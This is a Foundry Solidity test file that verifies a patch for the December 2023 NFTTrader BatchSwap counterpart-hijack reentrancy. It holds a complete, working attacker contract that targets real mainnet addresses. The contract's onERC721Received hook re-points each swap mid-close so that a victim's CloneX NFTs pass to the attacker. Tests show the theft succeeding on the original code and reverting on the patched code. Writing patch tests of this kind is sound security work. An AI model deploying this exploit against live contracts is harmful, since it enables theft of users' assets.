// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NFTTrader (Dec 2023) counterpart-hijack reentrancy.
//
// The fix (patch/fix.diff): BatchSwap.editCounterPart() requires the swap to still be
// Opened. closeSwapIntent() marks the swap Closed before it moves any token, so the
// attacker's onERC721Received can no longer re-point addressTwo to a victim mid-close.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/BatchSwap.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-12-NFTTrader_exp --match-path test/NFTTrader_patch.sol -vv

interface IUniV3PosNFTP {
    struct MintParams {
        address token0;
        address token1;
        uint24 fee;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Desired;
        uint256 amount1Desired;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
    }

    function setApprovalForAll(address operator, bool approved) external;

    function mint(
        MintParams memory params
    ) external payable returns (uint256 tokenId, uint128 liquidity, uint256 amount0, uint256 amount1);
}

interface IBatchSwap {
    struct swapIntent {
        uint256 id;
        address addressOne;
        uint256 valueOne;
        address addressTwo;
        uint256 valueTwo;
        uint256 swapStart;
        uint256 swapEnd;
        uint256 swapFee;
        uint8 status;
    }

    struct swapStruct {
        address dapp;
        address typeStd;
        uint256[] tokenId;
        uint256[] blc;
        bytes data;
    }

    function closeSwapIntent(address _swapCreator, uint256 _swapId) external payable;
    function createSwapIntent(
        swapIntent memory _swapIntent,
        swapStruct[] memory _nftsOne,
        swapStruct[] memory _nftsTwo
    ) external payable;
    function editCounterPart(uint256 _swapId, address _counterPart) external;
    function getWeiPayValueAmount() external view returns (uint256);
    function getSwapIntentByAddress(address _creator, uint256 _swapId) external view returns (swapIntent memory);
}

interface IERC721P {
    function ownerOf(uint256 tokenId) external view returns (address);
    function balanceOf(address owner) external view returns (uint256);
    function isApprovedForAll(address owner, address operator) external view returns (bool);
}

IUniV3PosNFTP constant UNIV3_POS = IUniV3PosNFTP(0xC36442b4a4522E871399CD717aBDD847Ab11FE88);
IBatchSwap constant NFTTRADER = IBatchSwap(payable(0xC310e760778ECBca4C65B6C559874757A4c4Ece0));
IERC721P constant CLONEX = IERC721P(0x49cF6f5d44E70224e2E23fDcdd2C053F30aDA28B);
address constant VICTIM = 0x23938954BC875bb8309AEF15e2Dead54884B73Db;
address constant ERC721_TAG = 0x58874d2951524F7f851bbBE240f0C3cF0b992d79; // BatchSwap's ERC721 typeStd
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
bytes32 constant SWAP_EVENT = keccak256("swapEvent(address,uint256,uint8,uint256,address)");

function swapIdFromLogs(Vm.Log[] memory entries) pure returns (uint256 id) {
    for (uint256 k; k < entries.length; ++k) {
        if (entries[k].emitter == address(NFTTRADER) && entries[k].topics[0] == SWAP_EVENT) {
            (id,) = abi.decode(entries[k].data, (uint256, address));
            return id;
        }
    }
    revert("swapEvent not found");
}

/// The DeFiHackLabs attack from test/NFTTrader_exp.sol (the inline ContractTest flow), moved
/// into its own contract so it can run against both versions: mint a bait UniV3 NFT, then per
/// victim token create a self-swap [bait, victim CloneX] and close it; the bait transfer's
/// onERC721Received re-points the counterpart to the victim.
contract NFTTraderAttacker {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 private swapId;

    receive() external payable {}

    function run(uint256[] memory victimTokenIds) external {
        IUniV3PosNFTP.MintParams memory params = IUniV3PosNFTP.MintParams({
            token0: USDC,
            token1: WETH,
            fee: 500,
            tickLower: 0,
            tickUpper: 100_000,
            amount0Desired: 0,
            amount1Desired: 0.001 ether,
            amount0Min: 0,
            amount1Min: 0,
            recipient: address(this),
            deadline: block.timestamp
        });
        (uint256 positionId,,,) = UNIV3_POS.mint{value: 0.001 ether}(params);
        UNIV3_POS.setApprovalForAll(address(NFTTRADER), true);

        for (uint256 i; i < victimTokenIds.length; ++i) {
            IBatchSwap.swapIntent memory intent;
            intent.addressTwo = address(this);
            IBatchSwap.swapStruct[] memory nftsOne = new IBatchSwap.swapStruct[](0);
            IBatchSwap.swapStruct[] memory nftsTwo = new IBatchSwap.swapStruct[](2);
            uint256[] memory bait = new uint256[](1);
            bait[0] = positionId;
            uint256[] memory loot = new uint256[](1);
            loot[0] = victimTokenIds[i];
            nftsTwo[0] = IBatchSwap.swapStruct(address(UNIV3_POS), ERC721_TAG, bait, new uint256[](0), "");
            nftsTwo[1] = IBatchSwap.swapStruct(address(CLONEX), ERC721_TAG, loot, new uint256[](0), "");

            vm.recordLogs();
            NFTTRADER.createSwapIntent{value: 0.005 ether}(intent, nftsOne, nftsTwo);
            swapId = swapIdFromLogs(vm.getRecordedLogs());
            NFTTRADER.closeSwapIntent{value: 0.005 ether}(address(this), swapId);
        }
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        NFTTRADER.editCounterPart(swapId, VICTIM); // re-point the swap's counterpart mid-close
        return this.onERC721Received.selector;
    }
}

contract NFTTraderPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc310e760778ecbca4c65b6c559874757a4c4ece0.hex";
    uint256[] tokenIds;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_799_414);
        vm.label(address(NFTTRADER), "NFTTrader");
        vm.label(address(CLONEX), "CloneX");
        vm.label(VICTIM, "Victim");
        tokenIds = [uint256(6670), 6650, 4843, 5432, 9870];
    }

    function _applyPatch() internal {
        vm.etch(address(NFTTRADER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (NFTTraderAttacker attacker) {
        attacker = new NFTTraderAttacker();
        vm.deal(address(attacker), 0.06 ether); // 0.001 mint + 5 x 0.01 swap fees
    }

    /// Control: on the original code the attacker takes all 5 of the victim's CloneX.
    function test_vulnerable_victimCloneXStolen() public {
        assertTrue(CLONEX.isApprovedForAll(VICTIM, address(NFTTRADER)), "victim approval");
        assertEq(CLONEX.balanceOf(VICTIM), 5);
        NFTTraderAttacker attacker = _newAttacker();
        attacker.run(tokenIds);
        for (uint256 j; j < tokenIds.length; ++j) {
            assertEq(CLONEX.ownerOf(tokenIds[j]), address(attacker), "stolen");
        }
        emit log_named_uint("vulnerable: victim CloneX after", CLONEX.balanceOf(VICTIM));
        emit log_named_uint("vulnerable: attacker CloneX after", CLONEX.balanceOf(address(attacker)));
        assertEq(CLONEX.balanceOf(VICTIM), 0);
    }

    /// Patched: the same attack reverts at the re-entrant editCounterPart; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        NFTTraderAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("Swap Status is not opened"));
        attacker.run(tokenIds);
        for (uint256 j; j < tokenIds.length; ++j) {
            assertEq(CLONEX.ownerOf(tokenIds[j]), VICTIM, "victim keeps every CloneX");
        }
        emit log_named_uint("patched: victim CloneX after", CLONEX.balanceOf(VICTIM));
        emit log_named_uint("patched: attacker CloneX after", CLONEX.balanceOf(address(attacker)));
        assertEq(CLONEX.balanceOf(VICTIM), 5);
        assertEq(CLONEX.balanceOf(address(attacker)), 0);
    }

    /// Patched: an honest swap still works. The creator escrows a CloneX, changes the
    /// counterpart while the swap is open, the new counterpart closes and receives it; the
    /// old counterpart cannot close, and the closed swap can no longer be edited.
    function test_patched_editCounterPartAndCloseStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        uint256 fee = NFTTRADER.getWeiPayValueAmount();
        emit log_named_uint("swap fee (wei)", fee);
        vm.deal(VICTIM, 1 ether);
        vm.deal(bob, 1 ether);
        vm.deal(carol, 1 ether);

        IBatchSwap.swapIntent memory intent;
        intent.addressTwo = bob;
        IBatchSwap.swapStruct[] memory nftsOne = new IBatchSwap.swapStruct[](1);
        uint256[] memory ids = new uint256[](1);
        ids[0] = 6670;
        nftsOne[0] = IBatchSwap.swapStruct(address(CLONEX), ERC721_TAG, ids, new uint256[](0), "");
        IBatchSwap.swapStruct[] memory nftsTwo = new IBatchSwap.swapStruct[](0);

        vm.recordLogs();
        vm.prank(VICTIM);
        NFTTRADER.createSwapIntent{value: fee}(intent, nftsOne, nftsTwo);
        uint256 id = swapIdFromLogs(vm.getRecordedLogs());
        assertEq(CLONEX.ownerOf(6670), address(NFTTRADER), "escrowed");

        vm.prank(VICTIM);
        NFTTRADER.editCounterPart(id, carol); // allowed: the swap is open
        assertEq(NFTTRADER.getSwapIntentByAddress(VICTIM, id).addressTwo, carol);

        vm.prank(bob);
        vm.expectRevert(bytes("You're not the interested counterpart"));
        NFTTRADER.closeSwapIntent{value: fee}(VICTIM, id);

        vm.prank(carol);
        NFTTRADER.closeSwapIntent{value: fee}(VICTIM, id);
        assertEq(CLONEX.ownerOf(6670), carol, "new counterpart received the CloneX");
        assertEq(NFTTRADER.getSwapIntentByAddress(VICTIM, id).status, 1, "Closed");

        vm.prank(VICTIM);
        vm.expectRevert(bytes("Swap Status is not opened"));
        NFTTRADER.editCounterPart(id, bob); // a closed swap cannot be edited any more
    }
}
